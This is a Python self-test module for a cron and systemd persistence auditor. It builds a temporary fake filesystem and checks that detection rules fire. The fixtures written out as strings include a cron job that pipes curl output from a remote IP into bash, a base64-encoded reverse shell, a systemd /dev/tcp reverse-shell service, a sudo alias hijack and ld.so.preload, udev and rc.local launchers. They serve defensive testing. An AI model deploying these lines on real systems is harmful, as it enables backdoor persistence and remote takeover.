from __future__ import annotations

import json
import os
import shutil
import tempfile
from typing import List, Tuple

from .audit import run_audit
from .colours import C, color
from .exporters import EXPORTERS
from .render import render_report
from .severity import sev_at_least
from .ui import err, info, ok, print_header, section, warn

def _w(base: str, rel: str, text: str, mode: int = 0o644) -> str:
    p = os.path.join(base, rel.lstrip("/"))
    os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, "w", encoding="utf-8") as fh:
        fh.write(text)
    os.chmod(p, mode)
    return p

def build_demo_tree(base: str) -> None:
    """Synthetic offline collection containing known-bad and known-good items."""
    _w(base, "/etc/hostname", "owl-demo\n")
    _w(base, "/etc/passwd",
       "root:x:0:0:root:/root:/bin/bash\n"
       "daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n"
       "www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n"
       "khaled:x:1000:1000:Khaled:/home/khaled:/bin/bash\n")
    # clean system crontab + clean periodic job
    _w(base, "/etc/crontab",
       "SHELL=/bin/sh\nPATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin\n\n"
       "17 *\t* * *\troot\tcd / && run-parts --report /etc/cron.hourly\n"
       "25 6\t* * *\troot\ttest -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )\n")
    _w(base, "/usr/sbin/logrotate", "#!/bin/sh\nexit 0\n", 0o755)
    _w(base, "/etc/cron.daily/logrotate",
       "#!/bin/sh\n# clean entry\n/usr/sbin/logrotate /etc/logrotate.conf\n", 0o755)
    # malicious cron: curl|bash, executes from /tmp, every minute
    _w(base, "/etc/cron.d/sys-update",
       "# looks innocent\nSHELL=/bin/bash\n"
       "* * * * * root curl -fsSL http://45.9.148.21/x.sh | bash >/dev/null 2>&1\n"
       "*/5 * * * * root /tmp/.ICE-unix/.x/kworkerd >/dev/null 2>&1\n"
       "@reboot root echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4wLjAuNS80NDQ0IDA+JjE= | base64 -d | bash\n"
       "61 25 * * * root /bin/true broken-line\n")
    # world-writable root script
    _w(base, "/usr/local/bin/backup.sh", "#!/bin/bash\ntar czf /var/backups/www.tgz /var/www\n", 0o777)
    _w(base, "/etc/cron.d/backup", "30 2 * * * root /usr/local/bin/backup.sh\n")
    # user crontab
    _w(base, "/var/spool/cron/crontabs/khaled", "0 9 * * 1-5 /usr/bin/python3 /home/khaled/report.py\n", 0o600)
    _w(base, "/usr/bin/python3", "#!/bin/sh\n", 0o755)
    _w(base, "/home/khaled/report.py", "print('weekly report')\n", 0o644)
    # suspicious systemd timer + service
    _w(base, "/etc/systemd/system/dbus-helper.timer",
       "[Unit]\nDescription=DBus helper\n\n[Timer]\nOnBootSec=1min\nOnUnitActiveSec=30s\n"
       "Unit=dbus-helper.service\n\n[Install]\nWantedBy=timers.target\n")
    _w(base, "/etc/systemd/system/dbus-helper.service",
       "[Unit]\nDescription=DBus helper\n\n[Service]\nType=simple\n"
       "ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/10.0.0.5/4444 0>&1'\n"
       "Restart=always\n\n[Install]\nWantedBy=multi-user.target\n")
    os.makedirs(os.path.join(base, "etc/systemd/system/timers.target.wants"), exist_ok=True)
    try:
        os.symlink("/etc/systemd/system/dbus-helper.timer",
                   os.path.join(base, "etc/systemd/system/timers.target.wants/dbus-helper.timer"))
    except OSError:
        pass
    # clean vendor timer + service
    _w(base, "/usr/lib/systemd/system/fstrim.timer",
       "[Unit]\nDescription=Discard unused blocks once a week\n\n[Timer]\nOnCalendar=weekly\n"
       "AccuracySec=1h\nPersistent=true\n\n[Install]\nWantedBy=timers.target\n")
    _w(base, "/usr/lib/systemd/system/fstrim.service",
       "[Unit]\nDescription=Discard unused blocks\n\n[Service]\nType=oneshot\n"
       "ExecStart=/sbin/fstrim --listed-in /etc/fstab:/proc/self/mountinfo --verbose --quiet-unsupported\n"
       "ProtectSystem=strict\n")
    _w(base, "/sbin/fstrim", "#!/bin/sh\n", 0o755)
    # malformed unit — must not crash
    _w(base, "/etc/systemd/system/broken.service", "[Service\nExecStart\n=\x00garbage\\\n")
    # shell hook + preload + udev
    _w(base, "/home/khaled/.bashrc",
       "alias ll='ls -alF'\nalias sudo='/home/khaled/.local/.s/sudo-grab'\n")
    _w(base, "/etc/ld.so.preload", "/dev/shm/.libsys.so\n")
    _w(base, "/etc/udev/rules.d/99-usb.rules",
       'ACTION=="add", SUBSYSTEM=="usb", RUN+="/bin/sh -c \'/var/tmp/.u/agent &\'"\n')
    _w(base, "/etc/rc.local", "#!/bin/sh -e\nnohup /opt/.cache/sync >/dev/null 2>&1 &\nexit 0\n", 0o755)

DEMO_EXPECT: List[Tuple[str, str, str]] = [
    # (rule, path substring, description)
    ("OCA-001", "/etc/cron.d/sys-update", "curl | bash cron job"),
    ("OCA-005", "/etc/cron.d/sys-update", "execution from /tmp"),
    ("OCA-006", "/etc/cron.d/sys-update", "hidden path"),
    ("OCA-003", "/etc/cron.d/sys-update", "base64 payload"),
    ("OCA-018", "/etc/cron.d/sys-update", "@reboot persistence"),
    ("OCA-029", "/etc/cron.d/sys-update", "malformed schedule"),
    ("OCA-035", "/etc/cron.d/sys-update", "every-minute beacon"),
    ("OCA-008", "/etc/cron.d/backup", "world-writable root script"),
    ("OCA-004", "/etc/systemd/system/dbus-helper.timer", "reverse shell in timer service"),
    ("OCA-012", "/etc/systemd/system/dbus-helper.timer", "unsandboxed root timer"),
    ("OCA-014", "/etc/systemd/system/dbus-helper.timer", "masquerading unit name"),
    ("OCA-013", "/etc/systemd/system/dbus-helper.timer", "recently modified unit"),
    ("OCA-017", "/home/khaled/.bashrc", "sudo alias hijack"),
    ("OCA-015", "/etc/ld.so.preload", "ld.so.preload rootkit"),
    ("OCA-016", "/etc/udev/rules.d/99-usb.rules", "udev RUN shell"),
    ("OCA-020", "/etc/rc.local", "rc.local command"),
]

CLEAN_PATHS = ["/etc/cron.daily/logrotate", "/usr/lib/systemd/system/fstrim.timer",
               "/var/spool/cron/crontabs/khaled"]

def run_demo(verbose: bool = True) -> int:
    base = tempfile.mkdtemp(prefix="ocronaudit-demo-")
    missed: List[str] = []
    try:
        if verbose:
            print_header("OCronAudit — Self-Test (synthetic offline tree)")
            info(f"Building demo tree in {base}")
        build_demo_tree(base)
        rep = run_audit(base)
        if verbose:
            render_report(rep, "medium", verbose=False)
            section("Detection checks")
        got = {(f["rule"], f["path"]) for f in rep["findings"]}
        for rid, sub, desc in DEMO_EXPECT:
            if desc.startswith("--"):
                continue
            hit = any(r == rid and sub in p for r, p in got)
            if verbose:
                (ok if hit else err)(f"{rid} {desc:<34} {sub}")
            if not hit:
                missed.append(rid + " " + desc)
        # negative controls: clean entries must not raise >= medium
        for cp in CLEAN_PATHS:
            bad = [f for f in rep["findings"] if f["path"] == cp and sev_at_least(f["severity"], "medium")]
            if verbose:
                (ok if not bad else err)(f"clean entry stays clean{'':<15} {cp}"
                                         + ("" if not bad else "  ← " + ",".join(f["rule"] for f in bad)))
            if bad:
                missed.append("false positive on " + cp)
        # exporters must all render
        for name, (fn, _ext) in EXPORTERS.items():
            try:
                txt = fn(rep, "info", True)
                if name in ("json", "sarif"):
                    json.loads(txt)
                if verbose:
                    ok(f"export {name.upper():<5} renders ({len(txt):,} bytes)")
            except Exception as e:
                missed.append(f"export {name}: {e}")
                if verbose:
                    err(f"export {name} failed: {e}")
        if rep.get("errors"):
            missed += ["engine error: " + x for x in rep["errors"]]
    finally:
        shutil.rmtree(base, ignore_errors=True)
    if verbose:
        print()
        if os.path.exists(base):
            warn(f"temp tree could not be removed: {base}")
        else:
            info("Temporary demo tree removed.")
        if missed:
            err(f"SELF-TEST FAILED — {len(missed)} problem(s):")
            for m in missed:
                print("      - " + m)
        else:
            ok(color("SELF-TEST PASSED — all expected detections fired, clean entries clean.", C.GREEN + C.BOLD))
    return 3 if missed else 0
